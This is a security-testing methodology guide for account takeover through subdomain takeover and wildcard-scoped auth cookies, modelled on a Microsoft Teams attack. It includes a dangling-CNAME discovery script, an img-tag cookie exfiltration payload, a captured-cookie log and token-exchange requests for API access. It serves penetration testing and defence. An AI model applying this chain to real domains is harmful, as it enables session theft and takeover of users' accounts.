# Account Takeover via Subdomain Takeover and Wildcard Cookie Exfiltration

## Overview

Wildcard-scoped auth cookie sent to any subdomain, including claimed via dangling CNAME. Victim's browser sends cookie on loading any resource from attacker-controlled subdomain — no XSS on main domain. Exfiltrated token exchanged for privileged session via token exchange API. Passive — no click required.

Demonstrated in Microsoft Teams attack: dangling CNAME + wildcard `authtoken` → exchange for `skypetoken` → full API access.

## Indicators of Vulnerability

- Auth cookies scoped to wildcard domain (`Domain=*.target.example.com` or `.target.example.com`)
- Subdomains with dangling CNAME pointing to unclaimed cloud resources (Azure, AWS, GitHub Pages, Heroku)
- Auth tokens sent on sub-resource requests (images, scripts, fonts) to subdomains
- Internal token exchange API accepting lower-privilege token, issuing higher-privilege session token
- Chat/messaging features rendering images from subdomains without sanitizing source URL

## Exploitation Methodology

1. **Enumerate subdomains** — passive + active enumeration.
2. **Identify dangling CNAMEs** — NXDOMAIN on CNAME target = unclaimed resource.
3. **Claim cloud resource** — Register/claim unclaimed cloud resource (Azure blob, S3 bucket, GitHub Pages repo) to control subdomain.
4. **Obtain TLS certificate** — Cookie likely `Secure` — use Let's Encrypt or cloud provider cert.
5. **Craft exfiltration payload** — Embed resource request pointing to attacker-controlled subdomain in location victim renders.
6. **Receive cookie** — Victim's browser sends wildcard-scoped auth cookie to attacker subdomain.
7. **Exchange for session token** — POST exfiltrated token to token exchange endpoint.
8. **ATO** — Use session token to call protected APIs.

## Example Requests and Responses

### Step 1 — Subdomain Enumeration and Dangling CNAME Discovery

```bash
bbot -t target.example.com -p subdomain-enum -rf passive --output-modules subdomains -o bbot_out
cp bbot_out/subdomains.txt subdomains.txt

while read sub; do
  cname=$(dig +short CNAME "$sub")
  if [ -n "$cname" ]; then
    result=$(dig +short "$cname")
    if [ -z "$result" ]; then
      echo "[DANGLING] $sub -> $cname"
    fi
  fi
done < subdomains.txt
```

### Step 2 — Inspect Cookie Scope

```http
HTTP/1.1 200 OK
Set-Cookie: authtoken=<token>; Domain=.target.example.com; Path=/; Secure; HttpOnly
#                                    ^ wildcard — any subdomain receives this cookie
```

### Step 3 — Craft Exfiltration Payload

```html
<img src="https://compromised-subdomain.target.example.com/x.gif">
```

**Attacker's server log:**
```
GET /x.gif HTTP/1.1
Host: compromised-subdomain.target.example.com
Cookie: authtoken=<victim_authtoken>    ← wildcard cookie sent automatically
```

### Step 4 — Exchange Token

```http
POST /api/authsvc/v1.0/authz HTTP/1.1
Host: target.example.com
Authorization: Bearer <victim_authtoken>
Content-Type: application/json

{}

HTTP/1.1 200 OK
{
  "token": "<skypetoken_or_session_token>",
  "expires": "..."
}
```

### Token Architecture

| Token | Scope | Used For |
|---|---|---|
| `authtoken` cookie | `*.target.example.com` (wildcard) | Sent automatically by browser for any subdomain resource requests |
| Session token (e.g., `skypetoken`) | App API | All authenticated API operations |

### Step 5 — Call Protected APIs

```http
GET /api/v1/messages HTTP/1.1
Host: api.target.example.com
Authentication: skypetoken=<session_token>
```

## Validation and Impact Demonstration

- Confirm subdomain control by hosting known file, verifying HTTPS service.
- Demonstrate cookie receipt: log `Cookie` header on attacker subdomain when victim loads embedded resource.
- Confirm token exchange: successful response with victim's authtoken.
- Show API access with obtained session token — victim-owned data in response.
- Show worm potential: if attack embedded in group chat, all members rendering it affected simultaneously.

## Testing Checklist

- [ ] Enumerate all subdomains: `bbot -t target.example.com -p subdomain-enum --output-modules subdomains`
- [ ] Check each for dangling CNAME (NXDOMAIN on CNAME target)
- [ ] Inspect `Set-Cookie` for wildcard domain scope
- [ ] Confirm auth tokens sent in cookies on image/resource loads to subdomains
- [ ] Test token exchange via POST to auth API
- [ ] Assess whether app renders attacker-controlled URLs in chat/email/notifications

## Key Takeaways

- Wildcard-scoped auth cookies dangerous: any subdomain — including attacker-claimed — automatically receives them on any resource request.
- Subdomain takeover via dangling CNAME doesn't require XSS on main domain.
- `Secure` cookie attribute doesn't prevent exfiltration via claimed subdomain with valid TLS cert.
- Token exchange APIs amplify cookie theft impact significantly.
- Resource-only triggers (images, scripts) allow passive exploitation — victim only needs to render content.
